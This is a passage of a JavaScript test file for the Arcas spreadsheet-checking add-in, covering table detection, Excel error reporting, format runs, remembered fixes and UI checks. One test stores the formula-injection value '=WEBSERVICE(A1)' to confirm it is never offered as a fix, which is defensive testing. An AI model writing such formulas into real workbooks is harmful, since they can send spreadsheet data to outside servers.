    assert.deepEqual([q.startRow, q.columns], [1, ["Item", "Q1 1", "Q1 2", "Q2 3"]], "AH-212: half the second row under a merged group names its columns");
    assert.deepEqual([c.startRow, c.columns.slice(0, 3)], [5, ["Code", "Qty", "Note"]], "AH-212: a data row is no second header row");
  }
  // labels: a header holds words, years or dates, never a plain number; a typed total on a row sparser than most is a
  // subtotal, a full row that says Total (a vendor, Total Wine) a record; one short word alone on a row is a record too
  {
    const G = [["Region", 2024, 2025], ["North", 5, 6], ["South", 7, 8], ["Grand total", 12, ""], ["", "", ""],
      ["Vendor", "Qty", "Ref"], ["Total Wine", 3, "a"], ["Acme", 4, "b"], ["R9", "", ""], ["", "", ""], ["Pass mark", 40, ""]];
    const { tables: [y, v], unread: u } = tablesFromGrid(G, null, 0, 0, null);
    assert.deepEqual([y.columns, y.layout, v.columns, v.layout, u], [["Region", "2024", "2025"], [2], ["Vendor", "Qty", "Ref"], [], ["A11:B11"]]);
    // under a table of 4 columns, a label and its number are no row of it; a block 3/4 as full is
    const T = [["Item", "Qty", "Cost", "Ref"], ["a", 1, 2, "x"], ["b", 3, 4, "y"], ["", "", "", ""]];
    assert.deepEqual(tablesFromGrid([...T, ["Pass mark", 40, "", ""]], null, 0, 0, null).unread, ["A5:B5"]);
    assert.deepEqual(tablesFromGrid([...T, ["c", 5, 6, ""]], null, 0, 0, null).tables.map((t) => t.rows.length), [4]);
  }
  // a header of two rows under no merge: words in the second row where the first is blank beside its group, numbers below
  {
    const G = [row("Item", "Costs", "", "Owner"), row("", "Jan", "Feb", ""), row("a", 1, 2, "Ann"), row("b", 3, 4, "Bob"), row("Title", "", "", "")];
    const t = tablesFromGrid(G.slice(0, 4).map((r) => r.slice(0, 4)), null, 3, 1, null).tables[0];
    assert.deepEqual([t.startRow, t.startCol, t.columns], [4, 1, ["Item", "Costs Jan", "Costs Feb", "Owner"]]);
    const flat = tablesFromGrid([["Item", "Owner", "Qty"], ["a", "Ann", 1], ["b", "", "x"]], null, 0, 0, null).tables[0];
    assert.equal(flat.startRow, 0, "AH-212: a first data row of words is no second header row when it fills under every header");
  }
  // AH-415: a blank spacer column inside one table is no edge (an IRS table: Year, blank, Basis, Percentage, blank, Deduction);
  // two tables of 2+ columns side by side stay two, and a column alone on fewer rows than the table beside it is not taken in
  {
    const G = [["Year", "", "Basis", "Percentage", "", "Deduction"], [2027, "", 10000, 8.93, "", 893], [2028, "", 10000, 8.92, "", 892], [2029, "", 10000, 8.93, "", 893]];
    assert.deepEqual(tablesFromGrid(G, null, 0, 0, null).tables.map((t) => [t.startCol, t.columns.length]), [[0, 6]], "AH-415: the Year beyond a spacer column is the table's");
    const S = [["Item", "Qty", "", "Code", "Price"], ["a", 1, "", "x", 5], ["b", 2, "", "y", 6]];
    assert.deepEqual(tablesFromGrid(S, null, 0, 0, null).tables.map((t) => t.startCol), [0, 3], "AH-415: two tables side by side stay two");
    const L = [["Item", "Qty", "", "Rate"], ["a", 1, "", 5], ["b", 2, "", ""], ["c", 3, "", ""]];
    assert.deepEqual(tablesFromGrid(L, null, 0, 0, null).tables.map((t) => t.columns), [["Item", "Qty"]], "AH-415: a column on fewer rows is not the table's");
    // fix round 2: two columns alone are never joined across a spacer (a statement's Item | FY2024 | FY2023, two lists side by side)
    const P = [["Item", "", "FY2024", "", "FY2023"], ...Array.from({ length: 30 }, (_, i) => [`Line ${i}`, "", 1000 + 37 * i, "", 900 + 41 * i])];
    assert.ok(!tablesFromGrid(P, null, 0, 0, null).tables.some((t) => t.columns.length > 1), "AH-415: lone columns stay apart");
  }
  // blank rows inside one table: the rows below, as full as its own, are more of it; a header there starts a new table
  {
    const G = [["Item", "Qty", "Total"], ["a", 5, 10], ["b", 6, 12], ["", "", ""], ["c", 7, 14], ["d", 8, 16]];
    assert.deepEqual(tablesFromGrid(G, null, 0, 0, null).tables.map((t) => t.rows.length), [5]);
    const H = [...G, ["", "", ""], ["Code", "Name", "Price"], ["x", "y", 3]];
    assert.deepEqual(tablesFromGrid(H, null, 0, 0, null).tables.map((t) => [t.startRow, t.rows.length]), [[0, 5], [7, 1]]);
    // a table three blank rows below is its own, never more of the one above
    const far = [...G.slice(0, 3), ["", "", ""], ["", "", ""], ["", "", ""], ["c", 7, 14]];
    assert.deepEqual(tablesFromGrid(far, null, 0, 0, null).tables.map((t) => t.rows.length), [2], "AH-212: 3 blank rows end a table");
    const near = [...G.slice(0, 3), ["", "", ""], ["", "", ""], ["c", 7, 14]];
    assert.deepEqual(tablesFromGrid(near, null, 0, 0, null).tables.map((t) => t.rows.length), [5], "AH-212: 2 blank rows do not");
  }
  // the pane holds a sheet of several tables as one, rows one after another: each table's startRow + 2 + g is still the
  // sheet row of row g, so every place that turns a row into a cell stays as it was
  const s = asSheet(tables, { sheet: "Costs", unread });
  assert.equal(s.rows.length, 2 + 9 + 3 + 4);
  assert.equal(place(s, 3), s.tables[1]);
  assert.equal(place(s, 3).startRow + 2 + 3, 9, "row 3 of the sheet object is sheet row 9 (Item b)");
  assert.deepEqual(local(place(s, 3)).rows, main.rows, "the engine gets a table's own rows");
  assert.equal(local(place(s, 3)).startRow, 6);
  assert.equal(biggest(s).columns, main.columns);
  assert.equal(rowAt(s, "C9"), 3);
  assert.equal(rowAt(s, "H8"), 12, "a cell of the table beside it is that table's row");
  assert.equal(rowAt(s, "Costs!B9:D9"), 3);
  assert.equal(rowAt(s, "A19"), null, "a cell no table holds opens no row");
  assert.equal(rowAt(s, "B9:B10"), null);
  const one = asSheet([tables[0]], { sheet: "S" });
  assert.equal(place(one, 1), one, "a sheet of one table is that table");
  assert.equal(local(one), one);
  assert.equal(rowAt(one, "B4"), 1);
  assert.deepEqual(areaOf("Sheet1!$C$6:$E$6"), { r1: 5, c1: 2, r2: 5, c2: 4 });
  assert.equal(areaOf("'a,b"), null);
  assert.equal(unreadSaid([]), "");
  assert.equal(unreadSaid(["A25"]), "Cell A25 on this sheet was not checked: it holds no table Arcas can read.");
  assert.equal(unreadSaid(["A4:A5", "C4:C5"]), "Cells A4:A5 and C4:C5 on this sheet were not checked: they hold no table Arcas can read.");
  assert.equal(unreadSaid(["A1:B2", "C3", "D4", "E5", "F6"]), "Cells A1:B2, C3, D4 and 2 more on this sheet were not checked: they hold no table Arcas can read.");
  // live: a finding in the table beside the main one is said at its own cell
  const verdicts = Array.from({ length: 18 }, () => ({}));
  verdicts[12] = { severity: "Medium", cells: ["Hours"], reason: "Hours 7", exact: { Hours: "y" } };
  verdicts[1] = { exact: { Rate: "x" } };
  verdicts[3] = { exact: { Hours: "z" } }; // the main table has no Hours: nothing to fix there
  assert.deepEqual(findingsAt(verdicts, s, {}, ["I8"]).map((f) => [f.cell, f.column]), [["I8", "Hours"]]);
  assert.deepEqual(exactFixes(verdicts, (k) => place(s, k).columns).map((x) => [x.k, x.j]), [[1, 1], [12, 1]]);
}
// AH-212: a plain sheet, one table and no merged area, is read exactly as tableFromGrid always read it: every adversarial
// bench table, the e2e's sheets of titles over a header, and one whose title rows sit far above
{
  const dir = new URL("../backend/bench/adversarial/", import.meta.url);
  const grids = [];
  for (const ep of readdirSync(dir).filter((d) => d.startsWith("ep"))) for (const f of readdirSync(new URL(`${ep}/`, dir))) {
    const t = JSON.parse(readFileSync(new URL(`${ep}/${f}`, dir), "utf8"));
    grids.push([[t.columns, ...t.rows], [t.columns.map(() => null), ...(t.formulas || t.rows.map((r) => r.map(() => null)))]]);
  }
  grids.push([[["Cost Report"], ["Period 9"], [""], ["Code", "Item", "Budget"], ["03-1", "Pour", 500], ["03-2", "Form", 700]].map((r) => [...r, "", ""].slice(0, 3)), null]);
  grids.push([[["Item", "Units", "Total"], ["Pen", 4, 8], ["Total", "", 8]], null]);
  assert.ok(grids.length >= 42);
  for (const [g, calc] of grids) {
    const { tables, unread } = tablesFromGrid(g, null, 2, 1, calc);
    const { fills, layout, ...t } = tables[0];
    assert.deepEqual([tables.length, t, fills, layout, unread], [1, tableFromGrid(g, null, 2, 1, calc), [], [], []], `AH-212: a plain sheet read as before (${g[0].slice(0, 3)})`);
  }
}

// AH-213: the cells Excel says break their drop-down list reach the engine as each table's own [row, column], the
// table's header and the cells beside it left out, at most INVALID a table; both new kinds have their words
{
  const t = { startRow: 4, startCol: 2, rows: Array.from({ length: 10 }, () => ["", "", ""]), columns: ["A", "B", "C"] };
  // data rows are sheet rows 6 to 15 (0-based 5 to 14), columns C to E (2 to 4)
  assert.deepEqual(invalidIn(t, [areaOf("Sheet1!D6"), areaOf("E15"), areaOf("C5"), areaOf("F7"), areaOf("D16")]), [[0, 1], [9, 2]],
    "AH-213: only cells inside the table's rows and columns, as its own row and column");
  assert.deepEqual(invalidIn(t, [areaOf("B4:D7")]), [[0, 0], [0, 1], [1, 0], [1, 1]], "AH-213: an area cut to the table");
  assert.deepEqual(invalidIn(t, []), []);
  assert.equal(INVALID, 1000);
  const big = { startRow: 0, startCol: 0, rows: Array.from({ length: 2000 }, () => [""]), columns: ["A"] };
  assert.equal(invalidIn(big, [areaOf("A2:A1001")]).length, INVALID, "AH-213: at the cap, every cell");
  assert.equal(invalidIn(big, [areaOf("A2:A1002")]).length, INVALID, "AH-213: past it, the first INVALID");
  assert.ok(KIND_WORDS.subtotal && KIND_WORDS.validation && ONE_CELL.has("validation") && !ONE_CELL.has("subtotal"),
    "AH-213: a value outside its list is a check of one cell, a subtotal never");
}
// AH-295: a money column's cell shown another way: the pane reads every cell's number format and sends each column's as
// [format, rows] runs (formatRuns), through a sheet of several tables too, null where a row's formats were not read or
// the runs outgrow what the engine takes
{
  const g = [["Item", "Amount"], ["a", 5], ["b", 6], ["c", 7], ["d", 8]], f = [["@", "$#,##0.00"], ["@", "$#,##0.00"], ["@", "General"], ["@", "General"], ["@", "0%"]];
  const t = tablesFromGrid(g, f, 0, 0, null).tables[0];
  assert.deepEqual(formatRuns(t), [[["@", 4]], [["$#,##0.00", 1], ["General", 2], ["0%", 1]]], "AH-295: each column's formats as runs, top to bottom");
  assert.equal(formatRuns(tablesFromGrid(g, f.slice(0, 3), 0, 0, null).tables[0]), null, "AH-295: rows whose formats were not read: none sent");
  assert.equal(formatRuns(tablesFromGrid(g, null, 0, 0, null).tables[0]), null);
  const sheet = asSheet([t, { ...t, startRow: 20, shown: [["@", "0%"], ["@", "0%"], ["@", "0%"], ["@", "0%"]] }], { sheet: "S" });
  assert.deepEqual(formatRuns(local(sheet.tables[1])), [[["@", 4]], [["0%", 4]]], "AH-295: a table of a sheet of several keeps its own rows' formats");
  assert.deepEqual(formatRuns(local(sheet.tables[0])), formatRuns(t));
  const mixed = asSheet([t, { ...t, startRow: 20, shown: null }], { sheet: "S" });
  assert.equal(formatRuns(local(mixed.tables[1])), null, "AH-295: a table of the sheet whose formats were not read sends none");
  assert.ok(formatRuns(local(mixed.tables[0])), "AH-295: and its neighbour's are still sent");
  const many = (n) => ({ columns: ["A"], rows: Array.from({ length: n }, () => [1]), shown: Array.from({ length: n }, (_, k) => [k % 2 ? "General" : "0.00"]) });
  assert.equal(FORMAT_RUNS, 5000);
  assert.equal(formatRuns(many(5000)).length, 1, "AH-295: at the cap, every run");
  assert.equal(formatRuns(many(5001)), null, "AH-295: past it, none");
  assert.ok(KIND_WORDS.format && !ONE_CELL.has("format"));
}

// AH-296: an accountant's final total wears a double underline: only a money column that holds a total is read, and each of
// its cells with a Double bottom goes to the engine as [row, column] of the table (at most INVALID); no money column, none sent
{
  const calc = [[null, null, null], [null, null, null], [null, "=SUM(R[-2]C:R[-1]C)", null]];
  const t = { columns: ["Item", "Amount", "Qty"], rows: [["a", 5, 1], ["b", 7, 2], ["Total", 12, 3]], calc };
  assert.deepEqual(totalColumns(t), [1], "AH-296: the columns that hold a total are the ones read");
  const read = (format, styles, fonts = [], table = false) => ({ 1: { formats: ["General", "General", format], styles, fonts, table } });
  assert.deepEqual(bordersOf(t, read("$#,##0.00", ["None", "Double", "Double"])), { money: [1], double: [[1, 1], [2, 1]] }, "AH-296: a dollar format");
  assert.deepEqual(bordersOf(t, read("_(* #,##0.00_);_(* (#,##0.00)", [])), { money: [1], double: [] }, "AH-296: accounting padding is money");
  assert.equal(bordersOf(t, read("0.00", ["Double"])), null, "AH-296: a plain number format is no money column");
  assert.equal(bordersOf(t, {}), null, "AH-296: nothing read, nothing sent");
  assert.deepEqual(bordersOf(t, read("$0", ["None", "None", "None"], ["None", "Double", "DoubleAccounting"])), { money: [1], double: [[1, 1], [2, 1]] },
    "AH-296: a Double or Double Accounting font underline is the line too");
  assert.deepEqual(bordersOf(t, read("$0", ["None", "None"], ["Single", "SingleAccounting"])), { money: [1], double: [] }, "AH-296: a single underline is not");
  assert.equal(bordersOf(t, read("$0", ["Double"], [], true)), null, "AH-296: a total in an Excel table, whose style draws the line, sends nothing");
  const net = { columns: ["Line", "Amount"], rows: [["a", 5], ["Total", 5], ["Net income", 5]],
    calc: [[null, null], [null, "=SUM(R[-1]C:R[-1]C)"], [null, "=R[-1]C-R[-2]C"]] };
  assert.equal(finalRow(net, 1), 2, "AH-296: the final line is the last formula reading rows above, at or after the last total");
  assert.equal(finalRow(t, 0), -1, "AH-296: a column with no total has none");
  assert.deepEqual(bordersOf(net, { 1: { formats: ["", "0.00", "$0"], styles: ["None", "None", "Double"], fonts: [], table: false } }), { money: [1], double: [[2, 1]] },
    "AH-296: the money format is the final line's, a net income under the totals");
  const many = { columns: ["A"], rows: Array.from({ length: 1002 }, () => [1]), calc: [...Array.from({ length: 1001 }, () => [null]), ["=SUM(R[-9]C:R[-1]C)"]] };
  const cut = bordersOf(many, { 0: { formats: Array(1002).fill("$0"), styles: Array(1002).fill("Double"), fonts: [], table: false } });
  assert.equal(cut.double.length, INVALID, "AH-296: at most INVALID double cells");
}
// AH-218: an Excel error in a cell no table holds was only "not checked" (when it sat beside a number) or not said at all
// (alone on its row): each is named with what it means, inside a table never (the scan says those), at most 3 named
{
  const g = [["Note", "", "", "", ""], ["Item", "Units", "Total", "", "#REF!"], ["a", 1, 2, "", ""], ["b", "#DIV/0!", 4, "", ""],
    ["", "", "", "", ""], ["#N/A", "", "", "", ""], ["", "", "", "", ""], ["Ratio", "#VALUE!", "", "", ""], ["", "", "", "", "#SPILL!"]];
  const calc = g.map((r) => r.map(() => null));
  calc[7][1] = "=RC[-1]/0";
  const { tables, errors, unread } = tablesFromGrid(g, null, 0, 0, calc);
  assert.equal(tables.length, 1);
  assert.deepEqual(unread, [], "AH-218: a block whose only formula shows an error is said as that error, never also as not checked");
  assert.deepEqual(tablesFromGrid(g.map((r, k) => (k === 7 ? ["Ratio", "x", "", "", ""] : r)), null, 0, 0, calc).unread, ["A8:B8"],
    "AH-218: a formula showing anything else is still not checked");
  assert.deepEqual(errors, [["E2", "#REF!"], ["A6", "#N/A"], ["B8", "#VALUE!"], ["E9", "#SPILL!"]],
    "AH-218: every Excel error no table holds, typed or a formula's, in sheet order; B4 inside the table never");
  assert.deepEqual(tablesFromGrid([["Item", "Units"], ["a", "#REF!"], ["b", 2]], null, 0, 0, null).errors, [], "AH-218: a plain sheet's errors are the scan's");
  assert.deepEqual(tablesFromGrid([["Item", "Units", "", "Ref"], ["a", 1, "", "#NAME? "], ["b", 2, "", "#REF"]], null, 3, 2, null).errors, [],
    "AH-218: only Excel's own error, exactly as Excel shows it");
  assert.deepEqual(tablesFromGrid([["Item", "Units", "", ""], ["a", 1, "", ""], ["b", 2, "", ""], ["", "", "", ""], ["Ratio", 5, "", "#NULL!"]], null, 3, 2, null).errors,
    [["F8", "#NULL!"]], "AH-218: at its sheet address");
  assert.deepEqual(tablesFromGrid([["Item", "Units", "", ""], ["a", 1, "", "#NULL!"], ["b", 2, "", ""]], null, 3, 2, null).errors, [],
    "AH-218: a plain sheet is one table its whole width, read by the scan: none said twice");
  assert.equal(errorsSaid([]), "");
  assert.equal(errorsSaid([["C40", "#REF!"]]), "Cell C40 on this sheet shows #REF!, outside any table Arcas checks: it points at a cell or sheet that was deleted.");
  assert.equal(errorsSaid([["C40", "#REF!"], ["D2", "#DIV/0!"]]),
    "Cells C40 (#REF!) and D2 (#DIV/0!) on this sheet show Excel errors, outside any table Arcas checks.");
  assert.equal(errorsSaid([["A1", "#N/A"], ["A2", "#N/A"], ["A3", "#NUM!"], ["A4", "#CALC!"], ["A5", "#NAME?"]]),
    "Cells A1 (#N/A), A2 (#N/A), A3 (#NUM!) and 2 more on this sheet show Excel errors, outside any table Arcas checks.");
}
// AH-218: "Changes Arcas made" lists the Undo records the workbook keeps, newest first, each value cut to 40 characters
{
  const rec = (sheet, code, cells) => ({ sheet, code, before: code, was: null, cells });
  const list = historyOf([rec("Sales", "a1.0", [["C11", -5, "General", "5", 5]]), rec("Sales", "b2.0", [["B81", "east ", "General", "East", "East"], ["C81", "", "General", "4", 4]]),
    rec("Q1 2026", "c3.0", [["D2", "x".repeat(50), "@", "y", "y"]])]);
  assert.deepEqual(list.map((h) => h.code), ["c3.0", "b2.0", "a1.0"], "AH-218: newest first");
  assert.deepEqual(list[2].cells, [["C11", "-5", "5"]], "AH-218: the cell, its old value and the new one as typed");
  assert.equal(list[0].cells[0][1], `${"x".repeat(39)}…`, "AH-218: a long value cut, never the whole cell");
  assert.equal(cellsSaid(list[1]), "B81 and C81 on Sales");
  assert.equal(cellsSaid(list[2]), "C11 on Sales");
  assert.deepEqual(historyOf([]), []);
}
// AH-214: a formula that breaks its siblings and a row under the wrong group say what to look for, and write nothing
for (const reason of ["Q2 is worked out differently from the 3 other cells of its row that share one formula (Q1, Q3, Q4)",
  "Budget FY is worked out differently from the 7 other rows of its column, which follow one pattern",
  'SKU "PTL-1193" starts like the rows under Power tools ("PTL-"), not like the other 7 under Hand tools ("HTL-")']) {
  rec = recommendFix(["Region", "Q2"], [["North", 5]], 0, null, reason, 0, 0);
  assert.ok(rec.explanation.includes("is the usual cause") && !rec.explanation.includes("Nothing here") && !rec.changes.length, rec.explanation);
}
assert.ok(KIND_WORDS.group && !ONE_CELL.has("group"), "AH-214: a row's group is judged against its neighbours, never one cell");

// AH-219 (John, 2026-11-25: "promote repeated manual fixes"): a fix the user accepted before for this same slip (its
// column, its kind of one-cell check, its old value exactly, as text) is offered first on the card, with a line that
// says so; a value the engine proves for that cell stays; Undo and Forget take it back out
{
  const box = fakeStorage();
  const cols = ["Region", "Units", "Total"], row = ["East", 7777, 170.43], kinds = [["limits", "Units"]];
  const advice = { explanation: "Units is 7777, past its limit of 90. Check it against the source; if it's right, leave it.", changes: [], guess: false };
  const offer = (rec = advice, ks = kinds, r = row, calc = null, c = cols) => withPast(rec, c, r, ks, calc, 22, 0);
  assert.equal(offer(), advice, "AH-219: nothing accepted before, nothing offered");
  remember("Units", "Units weird limit is 90; this is 7777", 7777, "42", "limits");
  let got = offer();
  assert.deepEqual(got.changes, [{ cell: "B22", new: "42" }], "AH-219: the same column, kind and old value: the fix accepted before");
  assert.equal(got.explanation, "You fixed this the same way before: Units 7777 became 42.",
    "AH-219: the line stands in for the advice, so the card fits the fix area it holds (fix round 1: Accept dropped 48 px at 320 px)");
  assert.ok(got.past, "AH-219: and the card is labelled the user's own fix");
  assert.deepEqual(offer(advice, [["limits", " units "]], row, null, ["Region", " units ", "Total"]).changes, [{ cell: "B22", new: "42" }],
    "AH-219: a header matches case and space blind, as Ask AI's memory reads it");
  assert.equal(offer(advice, [["limits", "Qty"]], row, null, ["Region", "Qty", "Total"]), advice, "AH-219: never another column's");
  assert.equal(offer(advice, [["whole_number", "Units"]]), advice, "AH-219: never another kind's");
  for (const v of [7778, 777, "7777 ", "77770"]) assert.equal(offer(advice, kinds, ["East", v, 170.43]), advice, `AH-219: never another old value's (${JSON.stringify(v)})`);
  assert.equal(offer(advice, kinds, row, ["East", "=C21*2", "=B22*2"]), advice, "AH-219: never over a formula");
  // the engine's own value for the cell: a proven one keeps the engine's card as it is, whatever it says; a guess gives way
  const proven = { ...advice, changes: [{ cell: "B22", new: "77.77" }] };
  assert.equal(offer(proven), proven, "AH-219: the row's own arithmetic or a proven typo that says otherwise wins");
  const agrees = { ...advice, changes: [{ cell: "B22", new: "42" }] };
  assert.equal(offer(agrees), agrees, "AH-219: the engine proves the same value: its own card, unchanged");
  const guessed = { ...advice, explanation: "A22 says east.", guess: true, unsure: ["B22"], changes: [{ cell: "B22", new: "77" }, { cell: "A22", new: "East" }] };
  got = offer(guessed);
  assert.deepEqual(got.changes, [{ cell: "B22", new: "42" }, { cell: "A22", new: "East" }], "AH-219: a guess gives way, first; another cell's fix stays after it");
  assert.equal(got.explanation, "You fixed this the same way before: Units 7777 became 42. A22 says east.", "AH-219: and the engine's words, which say why it changes");
  assert.deepEqual(offer({ ...guessed, changes: guessed.changes.slice(0, 1) }).changes, [{ cell: "B22", new: "42" }], "AH-219: a guess of that cell alone gives way");
  // stand-ins, sums and blanks are never the same slip twice; a kind left out of the record never matches
  assert.ok(SAME_SLIP.has("limits") && SAME_SLIP.has("spelling") && !["placeholder", "code", "shifted", "sum", "blank", "duplicate"].some((k) => SAME_SLIP.has(k)));
  remember("Units", "fix", "N/A", "40", "placeholder");
  assert.equal(pastFix("Units", "placeholder", "N/A"), null, "AH-219: a stand-in for no value hides that row's own value");
  remember("Units", "fix", "#N/A", "40", "type");
  assert.equal(pastFix("Units", "type", "#N/A"), null, "AH-219: nor an Excel error");
  remember("Units", "fix", "", "50", "limits");
  assert.ok(!pastFix("Units", "limits", "") && !pastFix("Units", "limits", " "), "AH-219: never a blank: its value is that row's own");
  remember("Units", "fix", 5000, "50");
  assert.equal(pastFix("Units", "limits", 5000), null, "AH-219: a fix kept with no kind (before AH-219) is never offered");
  // never a value Excel reads as a formula, nor one memory may have cut (30 characters), at its very limit
  remember("Units", "fix", 6000, "=WEBSERVICE(A1)", "limits");
  assert.equal(pastFix("Units", "limits", 6000), null, "AH-219: never a formula, whatever another page wrote");
  remember("Units", "fix", 6001, "-60", "limits");
  assert.equal(pastFix("Units", "limits", 6001).n, "-60", "AH-219: a minus number is a number");
  remember("Region", "fix", "Q".repeat(29), "R".repeat(29), "spelling");
  assert.equal(pastFix("Region", "spelling", "Q".repeat(29)).n, "R".repeat(29), "AH-219: 29 characters, whole");
  remember("Region", "fix", "S", "T".repeat(30), "spelling");
  remember("Region", "fix", "U".repeat(30), "V", "spelling");
  assert.ok(!pastFix("Region", "spelling", "S") && !pastFix("Region", "spelling", "U".repeat(30)), "AH-219: 30 characters may be cut: never offered");
  // Undo takes it back out, and so does Forget what the AI learned
  forget("Units", 7777, "42");
  assert.equal(offer(), advice, "AH-219: Undo of the fix takes the offer out");
  remember("Units", "fix", 7777, "42", "limits");
  clearAll();
  assert.equal(offer(), advice, "AH-219: Forget what the AI learned takes it out");
  delete globalThis.localStorage;
}

// AH-228 (the UX study, measured in a browser): the list, the row card and what Arcas learns
{
  // P-02: the stop link names the check on the column the card's fix changes, never only the row's first check
  const kinds = [["sum", "Total"], ["limits", "Units"]];
  assert.deepEqual(stoppable(kinds, ["Units"]), ["limits", "Units"], "P-02: a fix to Units offers to stop the usual range in Units, never totals in Total");
  assert.deepEqual(stoppable(kinds, []), ["sum", "Total"], "P-02: no fix: the row's first check, as before");
  assert.deepEqual(stoppable(kinds, ["Gone"]), ["sum", "Total"]);
  // P-01, P-02: the reach said plainly; a duplicate is the whole row, so its stop is the sheet's (the engine keys it on the
  // row's first column, pipeline.duplicates), never "duplicates in OrderDate"
  assert.equal(stopWords(["sum", "Amount"]), "totals in Amount");
  assert.equal(stopWords(["duplicate", "OrderDate"]), "duplicates");
  assert.equal(stopWords(["spelling", "Units.1"], (c) => c === "Units.1" ? "Units (column E)" : c), "spelling in Units (column E)");
  // P-19: what a Dismiss teaches, said
  assert.equal(taughtSaid([["limits", "Units"], ["sum", "Total"]], ["Units", "Total"], [7777, 10]), "Units 7777 is fine on this sheet from now on.");
  assert.equal(taughtSaid([["limits", "Units"], ["spelling", "Glass"]], ["Units", "Glass"], [7777, "Highball glass"]), "Units 7777 and Glass Highball glass are fine on this sheet from now on.");
  assert.equal(taughtSaid([["sum", "Total"], ["blank", "Units"]], ["Units", "Total"], ["", 10]), "", "P-19: a sum or a blank teaches nothing: nothing said");
  // P-01: each stopped check listed by its sheet, newest last, to check again
  assert.deepEqual(stoppedOf({ S: [["spelling", "Region"]], T: [["duplicate", "Date"], ["sum", "Total"]] }).map((x) => x.said),
    ["Spelling in Region on S", "Duplicates on T", "Totals in Total on T"]);
  assert.deepEqual(stoppedOf({ S: [["spelling", "Region"]] })[0].pair, ["spelling", "Region"]);
  assert.deepEqual(stoppedOf(null), []);
  // P-21: the kinds over the list, each with its rows, only when 2+ are present and the list holds more than 10 rows
  // (fix round 1: 7 buttons over a list of 5 put its first row about 470 px lower)
  const rows = [{ kinds: [["sum", "Total"], ["limits", "Units"]] }, { kinds: [["spelling", "Region"]] }, { kinds: [["sum", "Total"]] }, { kinds: [] }, { kinds: [["nonsense", "X"]] },
    ...Array.from({ length: 7 }, () => ({ kinds: [] }))];
  assert.equal(KIND_MIN, 11);
  const twelve = rows.map((_, i) => i);
  assert.deepEqual(kindsOf(twelve, rows), [["sum", 2], ["limits", 1], ["spelling", 1]], "P-21: most rows first, a row counted once a kind");
  assert.deepEqual(kindsOf(twelve.slice(0, KIND_MIN), rows), [["sum", 2], ["limits", 1], ["spelling", 1]], "P-21: 11 rows, the very limit: the filter shows");
  assert.deepEqual(kindsOf(twelve.slice(0, KIND_MIN - 1), rows), [], "fix round 1: 10 rows listed: no filter, the rows come up");
  assert.deepEqual(kindsOf([2, ...twelve.slice(5)], rows), [], "P-21: one kind: no filter");
  assert.equal(kindLabel("sum"), "Totals");
  assert.equal(kindLabel("limits"), "Usual range");
  assert.deepEqual(listed([0, 1, 2, 3], rows, "sum"), [0, 2]);
  assert.deepEqual(listed([0, 1, 2, 3], rows, null), [0, 1, 2, 3]);
  // P-20: rows past the first 50 can be reached, 20 more a press, never past a bound
  assert.equal(shownCount(6000, 0), 50);
  assert.equal(shownCount(6000, 1), 50 + MORE);
  assert.equal(shownCount(60, 3), 60);
  assert.equal(shownCount(100000, 100000), SHOWN_MAX, "P-20: the list never draws more than SHOWN_MAX rows");
  // P-09: a fix that only takes off a space shows the space and says where it was
  assert.deepEqual(spaceParts("Meals "), ["", "Meals", " "]);
  assert.deepEqual(spaceParts("  East"), ["  ", "East", ""]);
  assert.deepEqual(spaceParts("East"), ["", "East", ""]);
  assert.deepEqual(spaceParts(42), ["", "42", ""]);
  assert.equal(spaceNote("Meals ", "Meals"), "(a space at the end)");
  assert.equal(spaceNote(" Meals", "Meals"), "(a space at the start)");
  assert.equal(spaceNote(" Meals  ", "Meals"), "(spaces at both ends)");
  assert.equal(spaceNote("meals", "Meals"), "");
  assert.equal(spaceNote(5, 50), "");
  // P-39: a capitals or spaces fix is the column's own word: no receipt to check it against
  const caps = recommendFix(["Region", "Units"], [["east ", 5]], 0, {}, 'Region "east " looks like "East"', 0, 0, { Region: "East" });
  assert.deepEqual(caps.changes, [{ cell: "A2", new: "East" }]);
  assert.equal(caps.explanation, 'Region says "east " where the rest of the column says "East": same word, different capitals/spaces.',
    "P-39, fix round 1: the column's own word, said once, with no receipt line - " + caps.explanation);
  // fix round 1: how long a scan took is the hint's quiet text in the summary's line, never its bold heading
  assert.ok(/\.summary \.summary-time \{ font: 400 13px\/1\.5 var\(--sans\); font-variant-numeric: tabular-nums; color: var\(--muted\); \}/.test(css)
    && file("features/scan.js").includes('className: "summary-time", textContent: checkedIn(secs)'), "the summary's time is hint text");
}
// ---- AH-228 B (the UX study, measured in a browser): Options, notes, the footer, start-up words ----
{
  const part = (re) => re.exec(html)?.[0] || "";
  const flat = (x) => x.replace(/<[^>]+>/g, " ").replace(/\s+/g, " ").trim();
  // P-10: AI help says it works with no key in one line; the steps and the key box fold away, closed, every control kept
  const ai = part(/<details id="settings"[\s\S]*?(?=<details class="more">\s*<summary>Saved in this workbook)/), own = part(/<details id="own-key" class="more">[\s\S]*?<\/details>/);
  assert.ok(own && /<summary>Use your own Google key<\/summary>/.test(own) && ["ai-key", "save-key", "remove-key", "aistudio.google.com/apikey"].every((x) => own.includes(x)), "P-10: the key's steps and box under a closed Use your own Google key");
  assert.ok(flat(ai.replace(own, "")).split(" ").length < 110, `P-10: AI help outside its fold is short - ${flat(ai.replace(own, "")).split(" ").length} words`);
  assert.ok(file("features/ai.js").includes('"AI help works now, free, with a daily limit. For more answers, use your own free Google key."'), "P-10: the free AI in one line");
  // P-30: the first time the options name John they say who he is
  assert.ok(/John, who makes Arcas, gave you an invite code/.test(ai), "P-30: John, who makes Arcas");
  // P-18: Check words and Check subject rules under one closed fold under the list, each with its own What is sent?; Remove highlights outside
  const more = part(/<details id="ai-checks" class="more" hidden>[\s\S]*?<ul id="rules-list"[^>]*><\/ul>\s*<\/div>\s*<\/details>/);
  assert.ok(/<summary>More checks with AI<\/summary>/.test(more) && more.includes('id="odd-box"') && more.includes('id="rules-box"') && (more.match(/What is sent\?/g) || []).length === 2 && !more.includes("clear-highlights"),
    "P-18: More checks with AI folds both AI checks, closed");
  // P-25: Saved in this workbook as short points; Power BI in 2 sentences, Where the files are folded
  assert.ok((part(/<ul id="book-kept"[\s\S]*?<\/ul>/).match(/<li>/g) || []).length >= 7, "P-25: what the workbook keeps, one point each");
  assert.ok(/<details id="power-bi-files" class="more">\s*<summary>Where the files are<\/summary>/.test(html) && html.includes("%LOCALAPPDATA%\\AnomalyHunter"), "P-25: Where the files are, folded");
  // P-35: one press opens the limits, never "the slider above" (it is folded under Find problems)
  assert.ok(/<button id="edit-limits" class="link-btn">Exact limits per column<\/button>/.test(html) && !/<details[^>]*>\s*<summary>Exact limits/.test(html) && !/slider above/i.test(html), "P-35: one press opens the limits");
